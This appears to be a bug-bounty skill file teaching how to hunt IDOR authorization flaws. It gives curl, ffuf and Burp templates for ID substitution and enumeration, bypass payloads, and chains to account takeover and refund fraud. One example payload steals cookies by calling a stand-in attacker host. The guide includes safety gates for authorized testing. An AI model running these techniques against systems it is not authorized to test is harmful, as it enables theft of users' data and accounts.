---
name: hunt-idor
description: Hunt IDOR / BOLA — object-level and horizontal authorization failures. Covers ID enumeration (sequential/UUID/Relay-GID), cross-tenant/org ID substitution, HTTP-verb and API-version swaps, GraphQL node(id)/relation traversal, HTTP-parameter-pollution and nested-JSON ID wrappers. Advanced paid-report techniques: denial-response body leaks (403/302 still ship the object), second-order IDOR via import/export foreign-key injection, indirect/second-object references (parent_id, noteable_type), diff/compare leaks, auth-on-URL-but-action-on-body, secondary-representation endpoints (.json/export/translate/pdf), framework signed-asset URLs (Rails Active Storage), zombie endpoints from mobile RE, blind write/delete IDOR. VERTICAL privilege escalation and URL/method/path/header authz bypass are owned by hunt-access-control. Chains to hunt-ato, hunt-xss, hunt-graphql, hunt-business-logic. Use when hunting object-level access control on any target with user-owned resources.
sources: github, hackerone_public
report_count: 29
---

## Crown Jewel Targets

**Why IDOR pays big:**
- Direct access to other users' data without authentication bypass — clear, demonstrable impact
- Chains easily with privilege escalation, financial fraud, and account takeover
- Affects virtually every application with user-owned resources

**Highest-value asset types (by payout potential):**

| Asset Type | Why It Pays |
|---|---|
| Financial documents / billing APIs | PII + financial data exposure (Shopify, Uber, PayPal) |
| Private repositories / source code | IP theft, critical data loss (GitHub) |
| User messages / DMs | Privacy violation at scale (Reddit) |
| Account management endpoints | User addition, deletion, privilege escalation (PayPal, Mozilla) |
| Business/org administration | Cross-tenant escalation, employee PII (Uber) |
| Content moderation/admin actions | Operational sabotage (Reddit mod logs) |

**Programs that pay most for IDOR:**
- Platforms with multi-tenancy (SaaS, B2B tools)
- Fintech and payment processors
- Social platforms with private content
- Developer tools with org/repo isolation

---

## Attack Surface Signals

**URL patterns that scream IDOR:**
```
/api/v1/users/{id}/
/api/v*/orders/{order_id}
/invoices/download?id=
/reports/{uuid}/
/messages/{thread_id}
/admin/orgs/{org_id}/members
/migration/{migration_id}/files
/graphql (query params with IDs)
/api/business/{business_id}/
/vouchers/{voucher_id}/policy
```

**Response header signals:**
- `Content-Type: application/json` on endpoints accepting raw IDs
- No `X-Frame-Options` or CORS misconfigs paired with ID params
- `Authorization: Bearer` tokens that are user-scoped but hit org-level resources

**JavaScript source patterns:**
```javascript
// Look for hardcoded or interpolated IDs in JS
fetch(`/api/v1/users/${userId}/profile`)
axios.get('/invoices/' + invoiceId)
graphql query { billingDocument(id: $docId) }
// Redux/state stores exposing foreign IDs
state.currentUser.organizationId
```

**Tech stack signals:**
- GraphQL endpoints (query-based IDORs are often missed)
- REST APIs with sequential integer IDs (most vulnerable)
- UUIDs that are predictable or leaked in other responses
- Multi-tenant SaaS apps with `org_id`, `account_id`, `business_id` params
- Mobile apps (Burp the APK — mobile APIs often skip authorization checks)

---

## Step-by-Step Hunting Methodology

1. **Map all object references in the application**
   - Browse every feature authenticated as User A
   - Capture all requests in Burp Suite
   - Filter for requests containing: `id=`, `_id=`, `uuid=`, `/v1/{noun}/{id}`, query params with numeric/UUID values

2. **Enumerate ID types**
   - Sequential integers → enumerate ±1, ±100
   - UUIDs → check if they appear in other responses or JS files
   - Hashed IDs → check if leaked in public endpoints, metadata, or GraphQL introspection

3. **Create two separate accounts (same privilege level)**
   - User A: resource owner
   - User B: attacker account
   - Log all IDs belonging to User A while authenticated as User A

4. **Replay User A's resource IDs as User B**
   - Replace session cookie/token with User B's credentials
   - Send identical requests referencing User A's object IDs
   - Test ALL HTTP verbs: GET, POST, PUT, PATCH, DELETE on each endpoint

5. **Test cross-tenant/cross-org scenarios**
   - Create accounts in separate organizations/businesses
   - Test if Org B's session can reference Org A's IDs
   - Pay special attention to admin/management endpoints

6. **Test GraphQL specifically**
   - Run introspection: `{ __schema { queryType { fields { name } } } }`
   - For every query/mutation taking an `id` argument, substitute another user's ID
   - Test both queries (read) and mutations (write/delete)

7. **Test write/destructive operations, not just reads**
   - Can User B DELETE User A's resources?
   - Can User B MODIFY User A's content?
   - Can User B ADD themselves to User A's account?

8. **Chain IDORs together**
   - Use one IDOR's leaked data (org IDs, user IDs) to fuel the next
   - IDOR → leaked ID → second IDOR → privilege escalation

9. **Test state-changing edge cases**
   - Expired tokens/invites that can still be accepted
   - Race conditions on resource IDs
   - Indirect references: `?sort=id` or `?filter[user_id]=`

10. **Document the exact differential**
    - Confirm User B has NO legitimate access to User A's resource
    - Screenshot/log the 200 OK vs expected 403/404

---

## Payload & Detection Patterns

**Basic IDOR test with curl (swap cookie/token):**
```bash
# Get User A's resource ID while authenticated as A
curl -s -H "Cookie: session=USER_A_SESSION" \
  https://target.com/api/v1/invoices/12345

# Replay with User B's session
curl -s -H "Cookie: session=USER_B_SESSION" \
  https://target.com/api/v1/invoices/12345

# Success = 200 OK with User A's data
```

**GraphQL IDOR test:**
```bash
curl -s -X POST https://target.com/graphql \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ billingDocument(id: \"USER_A_DOC_ID\") { id amount pdfUrl } }"}'
```

**Enumerate sequential IDs with ffuf:**
```bash
ffuf -u "https://target.com/api/v1/orders/FUZZ" \
  -w ids.txt \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -mc 200 \
  -o idor_results.json
```

**Generate sequential ID wordlist:**
```python
# Generate IDs around a known value
known_id = 48291
with open("ids.txt", "w") as f:
    for i in range(known_id - 500, known_id + 500):
        f.write(str(i) + "\n")
```

**Burp Intruder payload for IDOR scanning:**
```
GET /api/messages/§12345§ HTTP/1.1
Host: target.com
Authorization: Bearer USER_B_TOKEN

# Mark §12345§ as injection point
# Use numeric sequential payload: 12000-13000
# Filter responses by length difference or status 200
```

**JavaScript scraping for leaked IDs:**
```bash
# Find IDs in JS bundles
curl -s https://target.com/static/app.js | grep -Eo '"id":"[a-f0-9-]{36}"' | sort -u

# Find object references in API responses
curl -s -H "Cookie: session=USER_A" \
  https://target.com/api/v1/dashboard | python3 -m json.tool | grep -i "_id"
```

**Grep patterns for source code review:**
```bash
# Missing authorization checks in common frameworks
grep -r "findById\|findOne\|getById" --include="*.js" .
grep -r "params\[:id\]\|params\['id'\]" --include="*.rb" .
grep -r "request\.args\.get\('id'\)" --include="*.py" .

# Look for direct ORM queries without user scoping
grep -r "Model\.find(params" --include="*.js" .
# vs secure pattern: Model.find({ id: params.id, userId: req.user.id })
```

**IDOR via HTTP method tampering:**
```bash
# Try undocumented methods
for method in GET POST PUT PATCH DELETE OPTIONS HEAD; do
  echo "=== $method ==="
  curl -s -X $method \
    -H "Authorization: Bearer USER_B_TOKEN" \
    https://target.com/api/v1/users/USER_A_ID/profile
done
```

---

## Common Root Causes

1. **Missing ownership check in ORM queries**
   ```javascript
   // VULNERABLE: fetches any record
   const invoice = await Invoice.findById(req.params.id);
   
   // SECURE: scopes to authenticated user
   const invoice = await Invoice.findOne({ _id: req.params.id, userId: req.user.id });
   ```

2. **Authorization at the route level, not object level**
   - Developer checks "is user logged in?" but not "does this user own this object?"
   - Middleware confirms authentication; individual handlers skip ownership validation

3. **Trusting client-supplied IDs in request bodies**
   - Mobile apps or SPAs send `org_id` in POST body; server uses it directly without verifying caller belongs to that org

4. **GraphQL resolvers without field-level authorization**
   - Query resolvers fetch by ID from database without checking if the requesting user has permission
   - Especially common when resolvers are auto-generated from schema

5. **Inconsistent authorization across HTTP verbs**
   - GET endpoint is protected; POST/DELETE on same resource path is not
   - Common in APIs built incrementally by different developers

6. **Indirect references exposed via related objects**
   - Object A (accessible) contains a reference to Object B (should be private)
   - Developer only protects direct access to B, not indirect references through A

7. **Race conditions and state-based IDORs**
   - Authorization checked at creation time, not at access time
   - Invites/tokens remain valid after the granting permission is revoked

8. **Multi-tenant isolation failures**
   - Developers implement per-user access control but forget cross-org boundaries
   - `user_id` check present; `org_id` / `tenant_id` check absent

---

## Bypass Techniques

**Defense: UUIDs instead of sequential integers**
- Bypass: UUIDs often leak in other API responses, notification emails, webhooks, GraphQL queries, or JS source
- Technique: Harvest UUIDs from accessible endpoints, then replay against restricted ones

**Defense: Indirect/hashed object references**
- Bypass: Decode the hash (often base64 or simple obfuscation), or find the original ID in another response
- Technique: `echo "dXNlcl8xMjM0NQ==" | base64 -d` → `user_12345`

**Defense: Short-lived tokens per resource**
- Bypass: Tokens sometimes reusable across users if server only validates token format, not binding
- Technique: Use your own token to access another user's resource ID

**Defense: Rate limiting on enumeration**
- Bypass: Slow enumeration (1 req/5s), use distributed IPs, or exploit non-enumeration IDORs (you already know the target's ID from another leak)

**Defense: Checking `user_id` in WHERE clause**
- Bypass: Check if the same endpoint exists at a different API version (`/v1/` vs `/v2/`) — authorization logic is often version-specific
- Technique: Check JS bundles for older API version calls

**Defense: CORS restrictions**
- Bypass: IDOR doesn't require cross-origin exploitation — you're testing API endpoints directly with your own session

**Defense: "Opaque" references via server-side sessions**
- Bypass: Look for any endpoint that *returns* the internal ID, then use it elsewhere; APIs often expose IDs in `Location` headers, error messages, or metadata

**Defense: Parameter filtering/WAF on common patterns**
- Bypass: Try nested JSON `{"data": {"id": "VICTIM_ID"}}`, HTTP parameter pollution `?id=own_id&id=victim_id`, or parameter name variations `user_id`, `userId`, `uid`, `account`

---

## Gate 0 Validation

Before writing the report, answer all three:

1. **What can the attacker DO right now?**
   Be specific: "Attacker with a valid account can send a GET request to `/api/v1/invoices/{victim_invoice_id}` and receive the victim's full billing document including name, address, and payment amount — without any relationship to that account."

2. **What does the victim LOSE?**
   Map to CIA triad: confidentiality (data exposed), integrity (data modified), or availability (data deleted). "Victim loses confidentiality of private financial records" or "Victim's content is deleted by a third party" — vague answers fail.

3. **Can it be reproduced in 10 minutes from scratch?**
   - Two fresh accounts created ✓
   - Exact HTTP request documented with victim's ID ✓
   - 200 OK response showing victim's data (or confirmed state change) ✓
   - No reliance on pre-existing state or timing ✓
   
   If you can't demo it reproducibly, do not file the report.

---

## Chains & Compositions (Senior Hunting)

Standalone IDOR gets paid at Low-Medium for cross-tenant *read*. The real money is in chaining IDOR to a *state-change* primitive that doesn't normally permit cross-tenant action — turning "I can see victim's data" into "I own victim's account". The six chains below are the highest-paying IDOR compositions on modern bug-bounty programs.

### Chain 1 — IDOR on `/api/users/{id}/email` + Missing Re-Auth → Password Reset → ATO

- **A.** Confirm IDOR on the email-change endpoint — request `PUT /api/users/{victim_id}/email {"email":"attacker@evil"}` from attacker's session; server changes the victim's email without ownership check.
- **B.** Hit the password-reset flow on the victim's account — server emails reset link to the **new** email (attacker's).
- **C.** Open reset link, set new password, log in as victim.
- **Impact:** Silent ATO — victim sees no email change notification because the change happens via API not via the user-facing "change email" UI which has its own audit log.
- **Real shape:** Classic ATO pattern across many SaaS bug-bounty disclosures 2018-2024. Cross-refs `hunt-ato` Path 2 (email change without re-auth).

### Chain 2 — IDOR on File-Download + Filename-Controlled `Content-Disposition` → Reflected-XSS-Via-Download → Session Theft

- **A.** IDOR on `/api/files/{id}/download` returns any user's file given the ID.
- **B.** The download endpoint sets `Content-Disposition: attachment; filename="<user-supplied-filename>"` without sanitising newlines or quotes — attacker uploads a file with filename `"; <script>fetch('https://attacker/x?c='+document.cookie)</script>; foo.txt`.
- **C.** Victim navigates to download → browser interprets the injected script in the response header context as HTML → JS runs same-origin → cookie/token exfil.
- **Impact:** ATO via IDOR + filename-controlled response header — neither primitive alone is critical; the chain is.
- **Real shape:** Multiple disclosed cases involving Office 365 SharePoint download endpoints, GitLab attachment downloads, SaaS export endpoints. Pairs with `hunt-xss` Chain 1 (response-header XSS class).

### Chain 3 — IDOR via GraphQL `node(id:)` GID + Relay Relation Traversal → Cross-Tenant Mass Data Extraction

- **A.** Target uses GraphQL with Relay-style global IDs (`gid://shopify/Customer/<n>` or base64-encoded `type:id` patterns).
- **B.** `node(id:"<victim_gid>") { ... on Customer { email orders { totalPrice paymentMethods { cardLast4 } } } }` — the top-level `node()` resolver auths the requester, but nested relations don't re-check ownership against the resolved Customer.
- **C.** Iterate IDs (decoding base64 to extract numeric, incrementing) to exfil emails, order totals, payment methods across the entire customer base.
- **Impact:** Mass cross-tenant PII / financial data extraction. Single bug, full database.
- **Real shape:** Shopify Billing IDOR H1 #2207248 ($5,000); HackerOne PolicyPageAssetGroup IDOR H1 #1618347 ($25,000). Cross-refs `hunt-graphql` Disclosed Report Citation #5 and #2.

### Chain 4 — IDOR on `/api/teams/{id}/members` + Mass-Assignment in Body → Role Escalation on Victim Team

- **A.** Standard horizontal IDOR — `POST /api/teams/{victim_team_id}/members {"email":"attacker@evil"}` adds attacker as a normal member without ownership check.
- **B.** The body accepts additional fields the API didn't filter: `{"email":"attacker@evil", "role":"OWNER", "permissions":["*"]}` — mass assignment leaks into the role field.
- **C.** Attacker is added to the victim team as OWNER. Now has full admin access to the victim team's resources and can remove the real owners.
- **Impact:** Cross-tenant privilege escalation via IDOR + mass assignment. The single most efficient takeover chain on SaaS team-management APIs.
- **Real shape:** Shopify undocumented `fileCopy` mutation H1 #981472 (2020, $2,000); Stripe `UpdateAtlasApplicationPerson` cross-tenant mutation H1 #1066203 (2020). Cross-refs `hunt-graphql` Disclosed Report Citation #7 and #8; pairs with `hunt-api-misconfig` Mass Assignment section.

### Chain 5 — Soft-Delete IDOR + Post-Removal Token Validity → Persistent Cross-Tenant Access

- **A.** Identify the "remove member" endpoint that flips an `active=false` flag but doesn't invalidate the session/PAT.
- **B.** Log in as the to-be-removed user; capture session cookie or PAT.
- **C.** Have the org admin remove the user via the normal flow. Wait. Re-issue API calls using the captured token — IDOR is now *temporal* (the user no longer has permission per the policy table, but the cached auth context still passes).
- **Impact:** Weeks of post-termination cross-tenant access; GDPR/CCPA breach exposure; potential extortion leverage.
- **Real shape:** Shopify removed-staff persistence class (2022). Cross-refs `hunt-misc` Chain 1 — same root cause shape, different starting primitive.

### Chain 6 — Double-IDOR (`/users/{id}/orders → /orders/{order_id}/refund`) → Financial Impact on Victim Merchant

- **A.** First IDOR: `GET /api/users/{victim_id}/orders` returns the victim's order list without ownership check — yields legitimate `order_id` values.
- **B.** Second IDOR: `POST /api/orders/{order_id}/refund` issues refunds without checking that the requester owns the merchant/order.
- **C.** Trigger refund on each of the victim merchant's recent orders. Money moves from merchant to customer (who is also attacker-controlled).
- **Impact:** Direct financial loss to the victim merchant. Mass-exploitable across the platform's merchant base.
- **Real shape:** Multiple disclosed e-commerce platform IDOR chains 2019-2023. Cross-refs `hunt-business-logic` Chain (financial impact via state-machine confusion).

### Operator-level pattern

When you confirm a read-IDOR at A, immediately ask: *what state-change accepts the same ID and might also be IDOR'd?* The chain is usually one of: (1) password reset / email change at terminal step → ATO; (2) refund / withdraw / transfer → financial; (3) role-change / membership-add → privilege escalation. If your read-IDOR doesn't compose to one of those, the standalone payout is what you get. Hunt for both halves — the second is often easier to find because it shares the same auth bug class as the first.

Cross-references:
- `hunt-ato` — Chain 1, 5
- `hunt-xss` — Chain 2
- `hunt-graphql` — Chains 3, 4
- `hunt-misc` — Chain 5
- `hunt-business-logic` — Chain 6

---

## Techniques From Disclosed Paid Reports (HackerOne)

Concrete, self-contained methods harvested from paid disclosures. Each is distinct from the enumeration/verb/GraphQL/param-pollution basics above — reach for these when the direct substitution returns 403/404 or when the obvious endpoint is locked down.

### T1 — Read the body of denial responses (403 / 401 / 302 / error bodies leak the object)

A 403/401/302 or an "access denied" page is *not* proof of protection — the object is often still serialized into the response body or a redirect payload. Always diff the full body, not just the status line.

- Access-denied response that still embeds the private report in its error body: `reference.json` endpoint — [#3862641](https://hackerone.com/reports/3862641) **($15,000)**.
- `302` redirect whose body still carries the attached PDF: increment the `id`, the app 302-redirects "back" but ships the victim's shot-record PDF inside the 302 body — [#1085782](https://hackerone.com/reports/1085782).
- Error message leaking partial data (credit-card last-4) from a save endpoint: `/profile_payment/save` — [#361984](https://hackerone.com/reports/361984).
- Detection: for every ID you substitute, record body length + body content even on non-200. Grep the 403/302 body for `email`, `"id"`, `pdf`, `token`, names. This is the inverse of the "200-but-no-data" false positive.

### T2 — Second-order IDOR via import / export (foreign-key injection)

When an app lets you import an archive/export it previously produced, the import often re-attaches objects by their raw foreign-key / `*_id` fields without re-scoping to you. Craft an export where relation IDs point at *other tenants'* objects, import it, and the objects get pulled into your project.

- GitLab project import — editing the export so relation attributes (`*_ids`, foreign keys) reference another project's incremental IDs, traversing the global ID space to steal issues/MRs/objects: [#743953](https://hackerone.com/reports/743953) **($20,000)** and the fix-bypass [#767770](https://hackerone.com/reports/767770) **($20,000)**.
- Method: export your own project → unzip → in the YAML/JSON, replace/add `*_id` and foreign-key attributes with target IDs (brute low integers) → re-zip → import → read imported objects. Blocklist fixes (`block all *_ids`) are frequently incomplete — retest after a patch.

### T3 — Indirect reference: mutate/read a hidden object through a secondary operation on a visible one

Authorization is checked on the *visible target* you're allowed to touch, but the operation also accepts an ID for a *second, hidden* object that is never re-checked. You never need read access to the hidden object.

- Type-swap the `noteable_type` so a note/comment attaches to a victim's **personal snippet** instead of an issue — leaks the private snippet title: `noteable_type=issue` → `personal_snippet` [#1751258](https://hackerone.com/reports/1751258) **($1,730)**.
- Link a malicious **child epic** to a victim's epic in an unrelated group via `parent_id` — no ownership check on the parent: [#1892200](https://hackerone.com/reports/1892200) **($1,160)**.
- Supply hidden/restricted **tag IDs as synonyms** of a visible tag — the controller only authorized the visible tag: [#3689633](https://hackerone.com/reports/3689633).
- Read a *hidden comment* by intercepting a benign secondary action (a "like" request) that echoes the hidden comment's content: [#2541962](https://hackerone.com/reports/2541962) **($500)**.
- Where to look: any request taking two object IDs (`parent_id`, `synonym_id`, `noteable_type`+`noteable_id`, `target_id`, `source_id`), "link/move/attach/merge" operations, and "add existing item to {project,board,group}".

### T4 — Read a private object by diffing / comparing it against one you can access

A compare/diff/merge feature takes two object IDs and renders their *difference* — leaking content of the side you can't read directly.

- GitHub Enterprise: create a diff between an accessible repo and a **private** repo to extract private code content — [#3124517](https://hackerone.com/reports/3124517) **($10,000)**.
- Generalize to any "compare", "diff", "merge preview", "what-changed", or "A vs B" view that accepts a second resource ID.

### T5 — Auth checked on the URL object, action applied to a different object in the body

The server authorizes against the resource named in the *URL/path*, then performs the write against a *different* resource ID taken from the request body. Classic cross-repo / cross-tenant write.

- GitHub: `POST /…/{repo_A}/settings/security_analysis/bypass_reviewers` authorized on `repo_A` (which you admin) but applied the change to `repo_B` in the body — [#3560256](https://hackerone.com/reports/3560256).
- GitHub Projects (Memex) bulk-update: permission verified on the project, column-value writes applied to issues/PRs in another repo without repo-write check — [#3527788](https://hackerone.com/reports/3527788), [#3527771](https://hackerone.com/reports/3527771).
- Method: when a request has both a path ID *and* a body/second ID, point the URL at a resource you legitimately own and the body ID at the victim's. Also test DELETE account destroy where session ≠ the account identified in the body — Firefox `POST /v1/account/destroy` with victim email + password-hash in the JSON while using the attacker's session: [#3154983](https://hackerone.com/reports/3154983).

### T6 — Secondary-representation endpoints skip the primary view's access check

Translate / export / PDF / print / summary / preview / `.json` sibling endpoints re-fetch the object through a different code path that forgot the authorization the main view enforces.

- Translation API returns private video descriptions / private-account content the normal view blocks: TikTok [#2921830](https://hackerone.com/reports/2921830), [#2868084](https://hackerone.com/reports/2868084).
- `autotranslate.translateMessage` returns the full message object of any room (private groups/DMs) with no room-access check: Rocket.Chat [#3713682](https://hackerone.com/reports/3713682).
- Where to look: for any protected object, probe `/{id}.json`, `/{id}/export`, `/{id}/pdf`, `/{id}/print`, `/{id}/translate`, `/{id}/summary`, `/{id}/preview`, report/clone variants — these are built later and under-tested.

### T7 — Framework signed-asset / storage URLs served without authorization

File frameworks expose blob/preview URLs that bypass the app's authz layer entirely; the URL token is weak, guessable, or simply unchecked.

- Rails **Active Storage** blob/preview URLs returning private files to unauthenticated users: [#3467641](https://hackerone.com/reports/3467641) **($100)**.
- Guessable token on a business-info endpoint: acronis.com API [#1182465](https://hackerone.com/reports/1182465) **($100)**.
- Where to look: `/rails/active_storage/blobs/…`, `/rails/active_storage/representations/…`, signed S3/GCS URLs echoed in API responses, `?token=` on download endpoints. Test each while logged out. EXIF/GPS is often *not* stripped from IDOR'd images — capture it as impact amplifier [#906907](https://hackerone.com/reports/906907) **($200)**.

### T8 — Legacy / "zombie" endpoints recovered from mobile reverse engineering

Decompile the APK/IPA and grep for API paths the web UI no longer calls. Deprecated endpoints frequently predate the current authorization layer and leak freely.

- Hardcoded legacy endpoint found by reversing the Android app, leaking other users' trip/driver details with no ownership check: [#3085742](https://hackerone.com/reports/3085742).
- Method: pull strings/URLs from the APK (see `apk-redteam-pipeline`), diff against endpoints the live web app uses, and replay the orphaned ones with your session + a victim ID.

### T9 — Blind IDOR on write / delete / action (no read-back)

Destructive and state-changing IDORs often return only `200`/`204` with no body — confirm the effect out-of-band rather than dismissing it. These pay the most (content destruction, mass deletion).

- Delete any user's Spotlight content by swapping the `id` in the delete request: Snapchat [#1819832](https://hackerone.com/reports/1819832) **($15,000)**.
- Delete all 4.4M private messages via an unauthorized `DELETE`: RedditGifts [#1213237](https://hackerone.com/reports/1213237) **($5,000)**.
- Blindly delete other users' poll drafts by ID [#3247386](https://hackerone.com/reports/3247386); delete messages after being banned from a channel using a captured message ID [#2028450](https://hackerone.com/reports/2028450).
- Confirm safely: act on a *second account you control* as the "victim", then verify from that account that the resource changed/vanished (204 + confirmed state change). Never mass-delete real users' data to prove a point — one controlled object is enough.

---

## Cross-role replay testing (you own this — when a role matrix exists)
If `out/<host>/access-matrix.json` is present (from `build-access-matrix.mjs`), it lists id-bearing
requests with the real ids harvested from each role's traffic, and each role's session is at
`out/<host>/roles/<role>/storage.json`. Test each `idor`-family job yourself with `send-as.mjs`:
```
AUTHORIZED=1 node send-as.mjs out/<host> <otherRole> <METHOD> <url-with-the-OWNER's-real-id>
```
- Replay an id-bearing request under a **different identity, keeping the owner's real id**. If the
  response body is the **owner's object** (compare to the owner's own `bodyHash`/length baseline in
  the matrix, and read `bodySnippet` to confirm it's their data, not a generic/empty page) → cross-tenant
  IDOR. A `401/403/404` (or a 200 with no real data) = not a finding.
- For id-bearing **writes**, `send-as` enforces safety: PUT/PATCH allowed (idempotent no-op write-back);
  DELETE/destructive POST only against the throwaway id `999000999` (gate oracle) or a `--disposable` object.
- Write confirmed findings to `findings/hunt-idor.json` with the two sessions + the owner-data proof.

## Related Skills & Chains

- **`hunt-auth-bypass`** — Object-level authorization failure plus route-level auth absence is the canonical IDOR-amplifier. Chain primitive: missing `req.user.id` scoping in ORM query + missing middleware on legacy `/v1/` route = unauthenticated cross-tenant data read via direct ID substitution → bulk PII dump without any session at all.
- **`hunt-ato`** — Profile-edit IDOR is the most direct path from "read someone's data" to "own their account." Chain primitive: `PATCH /api/users/{victim_uid}` accepts attacker's session + victim UID → set `email=attacker@evil.com` → trigger password reset → reset link arrives at attacker → full ATO without ever knowing victim credentials.
- **`hunt-graphql`** — GraphQL resolvers without field-level authorization are IDOR-by-default; introspection hands you the schema. Chain primitive: `__schema` introspection → enumerate every mutation accepting `id:` argument → substitute victim IDs across `updateUser`, `deleteOrg`, `transferBilling` mutations → mass IDOR fan-out from one introspection query.
- **`security-arsenal`** — Pull the IDOR Bypass Tables section for HTTP-parameter-pollution payloads (`?id=own&id=victim`), nested-JSON wrappers (`{"data":{"id":"VICTIM"}}`), and parameter-name variations (`uid`/`userId`/`user_id`/`account`) when the first direct substitution returns 403.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an IDOR that returns 200 but doesn't actually leak data (empty array, redacted fields, "access denied" in body with 200 status). The 200-but-no-data IDOR is the #1 N/A driver on H1/Bugcrowd.

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### Permission Hijacking at Scale (2025)
- **What:** Systematic methodology for finding permission/role hijacking across multi-tenant SaaS — escalating from low-priv to admin by abusing permission assignment APIs
- **When to use:** target has role/permission management UI (invite user, assign role, create team) — test whether the permission-granting API validates that the caller has the permission they're granting
- **Key insight:** many apps check "can this user call the assign-role endpoint" but NOT "does this user hold the role they're assigning" — a Member who can invite users can invite themselves as Admin by tampering the role parameter in the invite/assign request
- URL: https://albertofdr.github.io/post/permission-hijacking-2025/

### Authorization bypass due to cache misconfiguration (2024)
- **What:** IDOR/authz bypass via CDN or application cache — cached responses for user A served to user B
- **When to use:** target uses CDN/cache (Cloudflare, Akamai, Varnish, nginx proxy_cache) and returns user-specific data on cacheable endpoints (GET with `Vary` header missing or misconfigured)
- **Key insight:** if `/api/profile` returns user-specific data and the cache key doesn't include the session/auth header, the first user's response is cached and served to all subsequent users — test by requesting the same URL with two different sessions and checking if the second gets the first user's data
- URL: https://rikeshbaniya.medium.com/authorization-bypass-due-to-cache-misconfiguration-fde8b2332d2d

### One Token to rule them all — Entra ID Actor Tokens (2025)
- **What:** Privilege escalation via Azure AD/Entra ID actor tokens — a single compromised token grants Global Admin across all tenants
- **When to use:** target uses Microsoft Entra ID (Azure AD) for identity — check if actor tokens are properly scoped and if token exchange flows validate tenant boundaries
- **Key insight:** actor tokens in Entra ID's token exchange (on-behalf-of flow) can be replayed across tenant boundaries when the multi-tenant app doesn't validate the `tid` claim — one compromised service principal token escalates to Global Admin in any tenant that trusts the app
- URL: https://dirkjanm.io/obtaining-global-admin-in-every-entra-id-tenant-with-actor-tokens/